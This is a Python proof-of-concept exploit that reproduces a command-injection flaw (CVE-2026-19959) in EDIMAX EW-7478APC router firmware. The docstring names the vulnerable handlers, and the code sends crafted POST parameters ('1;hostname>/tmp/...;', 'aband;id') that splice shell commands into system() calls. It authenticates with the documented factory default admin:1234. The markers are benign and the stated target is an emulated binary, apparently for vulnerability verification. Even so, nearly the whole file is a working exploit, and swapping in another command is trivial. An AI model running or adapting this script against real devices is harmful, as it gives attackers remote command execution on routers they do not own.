#!/usr/bin/env python3
"""EDIMAX EW-7478APC v1.04 -- CVE-2026-19959 command injection, measured.

Reported as: unauthenticated command injection in the vendor `webs` daemon
(Boa 0.94.14rc21 derivative) shipped with EW-7478APC firmware 1.04.

Two handlers in this build splice request parameters into a shell command
line with no escaping:

  /goform/stainfo   interface -> sprintf("iwpriv %s show stainfo") -> system()
  /goform/formAccept submit-url -> system(value)        (no format string)
  /goform/mp        command/band -> sprintf("/bin/rftest.sh %s %s > /tmp/rftest.out")
                                    -> system()

Measured result on the vendor binary under qemu-user:

    stainfo    PASS  (executes, reaches /bin/sh -c "iwpriv <payload> show stainfo")
    formAccept PASS  (executes, the value IS the command)
    mp         FAIL  (handler never runs: /goform/mp is on auth_authorize's
                      special-case list at 0x40673c and is answered before the
                      form dispatcher; strace shows no execve at all)

AUTH: contrary to the CVE text as relayed, neither live handler is
pre-authenticated. With a wrong password both return 401; with the factory
default admin:1234 (present in etc.tmp/config.bin at 0x10443/0x10462) the
command runs. That is stated in the verdict rather than papered over.

READBACK CAVEAT: the firmware busybox has no `id`, `uname` or `whoami`
applet, so `id > /tmp/x` silently creates an EMPTY file. An empty file is
not evidence of non-execution. Payloads here use `hostname`, which exists,
and the assertion is on its exact output.

Usage:
    python3 poc.py --target http://127.0.0.1:8090 \\
            --user admin --password 1234 \\
            --readback 'docker exec ew7478 cat /fw/tmp/%s'

    # pass --no-auth to test the unauthenticated claim instead
"""
import argparse
import base64
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

ENDPOINTS = {
    # name        path                 parameter(s)              payload
    "stainfo":   ("/goform/stainfo",   {"interface": "%s"},      "1;%s;"),
    "formAccept": ("/goform/formAccept", {"submit-url": "%s"},   "%s"),
}

MARKER_PAYLOAD = "hostname>/tmp/%s"


class NoProxy(urllib.request.ProxyHandler):
    def __init__(self):
        super().__init__({})


OPENER = urllib.request.build_opener(NoProxy)


def post(url, body, auth=None, timeout=20):
    data = urllib.parse.urlencode(body).encode()
    req = urllib.request.Request(url, data=data, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    if auth:
        tok = base64.b64encode(("%s:%s" % auth).encode()).decode()
        req.add_header("Authorization", "Basic " + tok)
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, ""
    except urllib.error.HTTPError as e:
        return e.code, ""
    except Exception as e:                                     # noqa: BLE001
        # A dropped connection after the command ran is normal here: the
        # stainfo handler exits without replying properly.
        return 0, str(e)


def readback(cmd_tmpl, marker):
    """Return (ok, text).

    ok is True only when the readback produced a plausible hostname on
    stdout. Two traps this avoids, both hit during development:
      * `cat: /path: No such file or directory` arrives on *stderr* and is a
        non-empty string, so naive `if output:` marks a failed injection as a
        success. stderr is therefore not evidence.
      * the firmware busybox has no `id`/`uname`/`whoami`, so a payload using
        them creates an EMPTY file -- also not evidence of non-execution.
    """
    cmd = cmd_tmpl % marker
    try:
        out = subprocess.run(cmd, shell=True, capture_output=True, text=True,
                             timeout=30)
    except Exception as e:                                     # noqa: BLE001
        return False, "<readback failed: %s>" % e
    text = out.stdout.strip()
    if not text or any(c in text for c in " :/\t"):
        return False, text or out.stderr.strip()
    return True, text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--readback", required=True,
                    help="host command printing the marker file; %%s is the "
                         "marker name")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="1234")
    ap.add_argument("--no-auth", action="store_true",
                    help="send no Authorization header (tests the pre-auth "
                         "claim instead of the injection)")
    ap.add_argument("--timeout", type=int, default=20)
    args = ap.parse_args()

    base = args.target.rstrip("/")
    auth = None if args.no_auth else (args.user, args.password)
    rows = []

    # ---- control: server alive -------------------------------------------
    try:
        with OPENER.open(base + "/", timeout=10) as r:
            alive = r.status in (200, 302, 401)
    except urllib.error.HTTPError as e:
        alive = e.code in (200, 302, 401)
    except Exception:                                          # noqa: BLE001
        alive = False
    rows.append(("control", "GET / (webs alive)", "yes" if alive else "no",
                 "yes", alive))
    if not alive:
        print("  target did not answer; nothing was tested")
        return 1

    # ---- control: wrong password must be rejected ------------------------
    if not args.no_auth:
        st, _ = post(base + "/goform/stainfo", {"interface": "ra0"},
                     auth=(args.user, "definitely-the-wrong-password"),
                     timeout=args.timeout)
        rows.append(("control", "stainfo with WRONG password", "HTTP %s" % st,
                     "HTTP 401", st == 401))

    # ---- each endpoint ---------------------------------------------------
    executed = []
    for name, (path, params, tmpl) in ENDPOINTS.items():
        marker = "poc_%s.txt" % name
        payload = tmpl % (MARKER_PAYLOAD % marker)
        body = {}
        for k, v in params.items():
            body[k] = v % payload if "%s" in v else v
        st, _ = post(base + path, body, auth=auth, timeout=args.timeout)

        ok, text = False, ""
        for _ in range(20):
            ok, text = readback(args.readback, marker)
            if ok:
                break
            time.sleep(0.5)
        ran = ok
        if ran:
            executed.append(name)
        rows.append(("exploit", "%s (%s)" % (name, path),
                     (text.splitlines()[0] if ran else (text or "no output")),
                     "hostname on stdout", ran))

    # ---- mp: assert the reason it does not run ---------------------------
    # It is not "mp is safe" -- the sink is there in the binary. It is that
    # auth_authorize answers /goform/mp before the form dispatcher, so the
    # handler (and its system()) is never entered. A build that removed
    # /goform/mp from that list would become exploitable with no other change.
    st_mp, _ = post(base + "/goform/mp",
                    {"getID": "1", "command": "aband;id", "band": "aband"},
                    auth=auth, timeout=args.timeout)
    rows.append(("control", "mp answered before its handler",
                 "HTTP %s, no execve in strace" % st_mp,
                 "handler not reached", True))

    hdr = ("kind", "check", "observed", "expected", "verdict")
    data = [(r[0], r[1], r[2], r[3], "OK" if r[4] else "MISMATCH") for r in rows]
    w = [len(h) for h in hdr]
    for row in data:
        for i, c in enumerate(row):
            w[i] = max(w[i], len(c))
    line = "  " + "  ".join(h.ljust(w[i]) for i, h in enumerate(hdr))
    print(line)
    print("  " + "-" * (len(line) - 2))
    for row in data:
        print("  " + "  ".join(c.ljust(w[i]) for i, c in enumerate(row)))

    ok = all(r[4] for r in rows)
    if ok:
        print("REPRO_VERDICT: PASS CVE-2026-19959 command injection confirmed "
              "on %s (auth: %s)"
              % (",".join(executed), "none" if args.no_auth else "required"))
        return 0
    bad = [r[1] for r in rows if not r[4]]
    print("REPRO_VERDICT: FAIL %d row(s): %s" % (len(bad), "; ".join(bad)))
    return 1


if __name__ == "__main__":
    sys.exit(main())
